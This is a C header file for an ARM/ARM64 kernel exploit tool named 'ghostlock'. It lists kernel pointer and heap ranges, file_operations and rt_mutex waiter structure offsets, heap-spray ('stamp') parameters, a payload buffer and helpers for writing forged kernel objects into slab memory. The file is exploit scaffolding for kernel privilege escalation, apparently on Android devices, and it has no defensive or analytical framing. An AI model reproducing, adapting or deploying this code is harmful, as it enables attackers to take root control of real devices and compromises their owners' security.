#ifndef GL_ARCH_H
#define GL_ARCH_H

#include <stdint.h>
#include <string.h>

#if defined(GL_ARCH_ARM64) || (!defined(GL_ARCH_ARM) && defined(__aarch64__))

#define GL_ARCH_NAME "arm64"
#define GL_WORD 8u
#define GL_KERNEL64 1
typedef uint64_t gl_word;

#define GL_KPTR_LOW 0xffffff8000000000ull
#define GL_KPTR_HIGH 0xfffffffffffff000ull
#define GL_HEAP_LOW 0xffffffc000000000ull
#define GL_HEAP_HIGH 0xffffffc800000000ull

#define FOPS_LLSEEK 0x08u
#define FOPS_READ 0x10u
#define FOPS_WRITE 0x18u
#define FOPS_IOCTL 0x48u
#define FOPS_COMPAT_IOCTL 0x50u
#define FOPS_MMAP 0x58u
#define FOPS_OPEN 0x60u
#define FOPS_RELEASE 0x70u

#define RTM_WAITERS 0x08u
#define RTM_LEFTMOST 0x10u
#define RTM_OWNER 0x18u

#define RTW_PARENT_COLOR 0x00u
#define RTW_RB_RIGHT 0x08u
#define RTW_RB_LEFT 0x10u
#define RTW_TASK 0x30u
#define RTW_LOCK 0x38u
#define RTW_PRIO 0x40u
#define RTW_SIZE 0x48u

#define TSK_USAGE 0x28u

#define CFB_PAGE 0x10u
#define CFB_MUTEX 0x20u
#define CFB_MUTEX_SIZE 0x28u
#define CFB_NEEDS_READ_FILL 0x48u
#define CFB_READ_IN_PROGRESS 0x4cu
#define CFB_WRITE_IN_PROGRESS 0x4du

#define STAMP_LEN 264u
#define STAMP_STEP 8u
#define STAMP_OFFSET_HINT 72u
#define STAMP_SWEEP_METHODS 1
#define STAMP_METHOD_BUDGET 200u
#define STAMP_METHOD_PASSES 2u
#define STAMP_HANDSHAKE_SPINS 20000000u
#define STAMP_OFFSET_RETRIES 8u
#define STAMP_HINT_TRIES 4u

#if defined(__arm__)
#define STAMP_COMPAT 1
#define STAMP_USER_LEN 260u
#define STAMP_KGAP_AT 4u
#define STAMP_KGAP_LEN 4u
#endif

#define MM_OBJ_SIZE 0x340u

#define KS_MM_LOW GL_HEAP_LOW
#define KS_MM_SPAN_DEFAULT 0x80000000ull
#define KS_KEY_MODELS 2u

#elif defined(GL_ARCH_ARM) || defined(__arm__)

#define GL_ARCH_NAME "arm"
#define GL_WORD 4u
#define GL_KERNEL64 0
typedef uint32_t gl_word;

#define GL_KPTR_LOW 0xc0000000ull
#define GL_KPTR_HIGH 0xf0000000ull
#define GL_HEAP_LOW 0xc1300000ull
#define GL_HEAP_HIGH 0xf0000000ull

#define FOPS_LLSEEK 0x04u
#define FOPS_READ 0x08u
#define FOPS_WRITE 0x0cu
#define FOPS_IOCTL 0x24u
#define FOPS_COMPAT_IOCTL 0x28u
#define FOPS_MMAP 0x2cu
#define FOPS_OPEN 0x30u
#define FOPS_RELEASE 0x38u

#define RTM_WAITERS 0x04u
#define RTM_LEFTMOST 0x08u
#define RTM_OWNER 0x0cu

#define RTW_PARENT_COLOR 0x00u
#define RTW_RB_RIGHT 0x04u
#define RTW_RB_LEFT 0x08u
#define RTW_TASK 0x18u
#define RTW_LOCK 0x1cu
#define RTW_PRIO 0x20u
#define RTW_SIZE 0x24u

#define TSK_USAGE 0x08u

#define CFB_PAGE 0x10u
#define CFB_MUTEX 0x18u
#define CFB_MUTEX_SIZE 0x18u
#define CFB_NEEDS_READ_FILL 0x30u
#define CFB_READ_IN_PROGRESS 0x34u
#define CFB_WRITE_IN_PROGRESS 0x35u

#define STAMP_LEN 260u
#define STAMP_STEP 4u
#define STAMP_OFFSET_HINT 16u
#define STAMP_SWEEP_METHODS 0
#define STAMP_OFFSET_RETRIES 8u
#define STAMP_PIN_BOOTS 10u
#define STAMP_HANDSHAKE_SPINS 20000000u

#define MM_OBJ_SIZE 0x1c0u

#define KS_MM_LOW 0xc0000000ull
#define KS_MM_SPAN_DEFAULT 0x30000000ull
#define KS_KEY_MODELS 2u

#else
#error "ghostlock supports arm and arm64 only, define GL_ARCH_ARM or GL_ARCH_ARM64"
#endif

#define GL_A(x) ((unsigned long long)(x))
#define MM_OBJS_MAX 32u
#define TSK_PRIO_SEED_WORDS 3u
#define TSK_PRIO_SEED_VALUE 120u
#define TSK_USAGE_SEED 0x100u
#ifndef STAMP_COMPAT
#define STAMP_COMPAT 0
#define STAMP_USER_LEN STAMP_LEN
#define STAMP_KGAP_AT STAMP_LEN
#define STAMP_KGAP_LEN 0u
#endif
#define STAMP_WAITER_LEN RTW_SIZE
#define STAMP_FOPS_WITNESS RTW_RB_RIGHT
#define PAYLOAD_LEN 0xc0

static uint8_t payload[PAYLOAD_LEN];
static int g_leak_mode;

static inline void slab_word(uint8_t *p, unsigned off, gl_word value) {
    memcpy(p + off, &value, sizeof(value));
}

static inline void slab_u32(uint8_t *p, unsigned off, uint32_t value) {
    memcpy(p + off, &value, sizeof(value));
}

#endif
